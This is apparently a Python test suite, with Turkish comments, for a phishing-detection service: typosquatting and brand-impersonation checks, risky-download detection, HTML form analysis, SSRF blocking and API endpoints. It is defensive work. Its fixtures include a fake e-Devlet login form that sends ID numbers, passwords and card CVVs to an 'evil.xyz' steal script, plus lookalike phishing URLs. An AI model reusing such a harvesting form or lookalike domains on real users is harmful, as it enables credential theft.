"""Faz 1 & Faz 2 güvenlik motoru, derin sayfa tarayıcısı ve FastAPI uç noktaları testleri."""

from pathlib import Path
import sys
import tempfile

from fastapi.testclient import TestClient

PROJE_KOKU = Path(__file__).resolve().parent.parent
if str(PROJE_KOKU) not in sys.path:
    sys.path.insert(0, str(PROJE_KOKU))

from backend.main import app
from backend.security_checks import (
    ThreatIntelStore,
    analyze_html_content,
    check_brand_impersonation,
    check_dangerous_download,
    is_shortener_url,
    ozel_veya_yerel_ip_mi,
    run_security_pipeline,
)
from ml.features import ozellik_cikar


def test_brand_impersonation():
    assert check_brand_impersonation("https://edevlet-iade-kontrol.example.xyz/giris")["impersonated"] is True
    assert check_brand_impersonation("https://z1raatbank.example.net/dogrulama")["impersonated"] is True
    assert check_brand_impersonation("https://paypa1.com/signin")["impersonated"] is True
    assert check_brand_impersonation("https://g00gle.com/account")["impersonated"] is True
    assert check_brand_impersonation("https://ptt-kargo-odeme.top/takip")["impersonated"] is True
    assert check_brand_impersonation("https://example.com@paypal-giris.example.net/verify")["impersonated"] is True

    resmi_edevlet = check_brand_impersonation("https://www.turkiye.gov.tr/")
    assert resmi_edevlet["is_official"] is True and resmi_edevlet["impersonated"] is False

    resmi_wiki = check_brand_impersonation("https://tr.wikipedia.org/wiki/PayPal")
    assert resmi_wiki["is_official"] is True and resmi_wiki["impersonated"] is False

    resmi_gh = check_brand_impersonation("https://github.com/MalikErdem/phishing-hover-guard")
    assert resmi_gh["is_official"] is True and resmi_gh["impersonated"] is False
    print("[OK] Marka taklidi & typosquatting testleri geçti.")


def test_dangerous_downloads():
    d1 = check_dangerous_download("https://kargo-belge.example.org/indir/fatura_2026.pdf.exe")
    assert d1["risky_download"] is True and d1["double_extension"] is True and d1["severity"] == "critical"

    d2 = check_dangerous_download("https://hizli-destek.example.xyz/uygulama/guncelleme.apk")
    assert d2["risky_download"] is True and d2["severity"] == "high"

    d3 = check_dangerous_download("https://destek.example.org/belge/fatura_ekstre.zip")
    assert d3["risky_download"] is True and d3["severity"] == "medium"

    d4 = check_dangerous_download("https://www.wikipedia.org/wiki/Python")
    assert d4["risky_download"] is False
    print("[OK] Tehlikeli dosya & çift uzantı testleri geçti.")


def test_html_deep_analyzer():
    # Sahte e-Devlet giriş formu + farklı domaine veri gönderen phishing HTML'i
    sahte_html = """
    <html>
      <head>
        <title>e-Devlet Kapısı - Kimlik Doğrulama</title>
      </head>
      <body>
        <h1>e-Devlet İade Başvurusu</h1>
        <form action="https://veri-calan.evil.xyz/steal.php" method="POST">
          <input type="text" name="tckimlik" placeholder="TC Kimlik No">
          <input type="password" name="sifre" placeholder="Şifre">
          <input type="text" name="cvv" placeholder="Kart CVV">
        </form>
      </body>
    </html>
    """
    sonuc = analyze_html_content(sahte_html, "https://hizli-destek-2026.xyz/form")
    assert sonuc["scanned"] is True
    assert sonuc["password_fields"] == 1
    assert "tckimlik" in sonuc["sensitive_fields"]
    assert "cvv" in sonuc["sensitive_fields"]
    assert "evil.xyz" in sonuc["cross_domain_form_targets"]
    assert sonuc["content_brand_spoof"] == "e-Devlet"
    assert sonuc["risk_boost"] >= 90.0

    # Normal zararsız sayfa
    masum_html = "<html><head><title>Kişisel Blog</title></head><body><h1>Merhaba Dünya</h1></body></html>"
    sonuc_masum = analyze_html_content(masum_html, "https://ornekblog.org/yazi")
    assert sonuc_masum["risk_boost"] == 0.0
    assert sonuc_masum["findings"] == []
    print("[OK] Güvenli HTML/form/marka-taklidi derin tarayıcı testleri geçti.")


def test_ssrf_and_shortener():
    assert ozel_veya_yerel_ip_mi("127.0.0.1") is True
    assert ozel_veya_yerel_ip_mi("192.168.1.10") is True
    assert ozel_veya_yerel_ip_mi("10.0.0.5") is True
    assert ozel_veya_yerel_ip_mi("::1") is True
    assert ozel_veya_yerel_ip_mi("8.8.8.8") is False

    assert is_shortener_url("https://bit.ly/3abc") is True
    assert is_shortener_url("https://tinyurl.com/abc") is True
    assert is_shortener_url("https://www.wikipedia.org/") is False
    print("[OK] SSRF ve kısaltıcı tespiti testleri geçti.")


def test_sqlite_threat_store_and_shared_domains():
    with tempfile.TemporaryDirectory() as tmp:
        store = ThreatIntelStore(Path(tmp) / "test.db")
        store.upsert_threats([
            ("https://kotu-oltalama.xyz/giris", "kotu-oltalama.xyz", "openphish", "phishing"),
            ("https://docs.google.com/forms/d/e/sahte-form", "google.com", "openphish", "phishing"),
        ])

        assert store.lookup_threat("https://kotu-oltalama.xyz/giris")["matched"] is True
        assert store.lookup_threat("https://kotu-oltalama.xyz/baska")["matched"] is True
        assert store.lookup_threat("https://docs.google.com/forms/d/e/sahte-form")["matched"] is True
        assert store.lookup_threat("https://docs.google.com/forms/d/e/masum-anket")["matched"] is False

        store.set_cache("rdap:yeni-site.xyz", "rdap", {"checked": True, "domain_age_days": 4}, ttl_sn=300)
        oz = ozellik_cikar("https://yeni-site.xyz/login")
        sonuc = run_security_pipeline("https://yeni-site.xyz/login", ml_score=40.0, ozellikler=oz, store=store, deep=False)
        assert sonuc["final_score"] >= 72.0
        assert any("4 gün önce" in r for r in sonuc["reasons"])
    print("[OK] SQLite tehdit veritabanı, paylaşımlı domain koruması ve RDAP hibrit testi geçti.")


def test_fastapi_endpoints():
    with TestClient(app) as client:
        r_health = client.get("/health")
        assert r_health.status_code == 200
        h = r_health.json()
        assert h["status"] == "ok"
        assert h["version"] == "0.4.0"
        assert h["feature_count"] == 44
        assert h["active_integrations"]["on_demand_deep_scan"] is True

        # SSRF koruması /deep-scan üzerinde de yerel IP'yi engellemeli
        r_ssrf = client.post("/deep-scan", json={"url": "http://127.0.0.1:8000/health"})
        assert r_ssrf.status_code == 200
        d_ssrf = r_ssrf.json()
        assert d_ssrf["color"] == "red"
        assert d_ssrf["checks"]["page_scan"].get("ssrf_blocked") is True

        senaryolar = [
            ("https://www.turkiye.gov.tr/", "green"),
            ("https://tr.wikipedia.org/wiki/Tanr%C4%B1m,_Bu_%C3%96l%C3%BCmc%C3%BCl_A%C5%9Fktan_Kurtulmama_Yard%C4%B1m_Et", "green"),
            ("https://en.wikipedia.org/w/index.php?title=Special:CreateAccount&returnto=Main+Page&returntoquery=action%3Dedit", "green"),
            ("https://edevlet-iade-kontrol.example.xyz/giris", "red"),
            ("https://paypa1.com/signin", "red"),
            ("http://192.168.1.10/login.php", "red"),
            ("https://example.com@paypal-giris.example.net/verify", "red"),
            ("https://kargo-belge.example.org/indir/fatura_2026.pdf.exe", "red"),
            ("https://hizli-destek.example.xyz/uygulama/guncelleme.apk", "red"),
        ]

        print("\n--- FastAPI /predict (Aşama 1 Hızlı Mod) Sonuçları ---")
        for url, beklenen_renk in senaryolar:
            r = client.post("/predict", json={"url": url, "deep": False})
            assert r.status_code == 200, f"Hata {url}: {r.text}"
            veri = r.json()
            print(f"  [{veri['color'].upper():6}] %{veri['risk_score']:5.1f} ({veri['latency_ms']:4.1f} ms) | {url}")
            if veri["reasons"]:
                print(f"           Gerekçeler: {' | '.join(veri['reasons'])}")
            assert veri["color"] == beklenen_renk, f"{url} için beklenen {beklenen_renk}, gelen {veri['color']} ({veri})"

    print("[OK] FastAPI /health, /predict ve /deep-scan SSRF testleri geçti.")


if __name__ == "__main__":
    test_brand_impersonation()
    test_dangerous_downloads()
    test_html_deep_analyzer()
    test_ssrf_and_shortener()
    test_sqlite_threat_store_and_shared_domains()
    test_fastapi_endpoints()
    print("\nTÜM FAZ 1 + FAZ 2 TESTLERİ BAŞARIYLA GEÇTİ!")
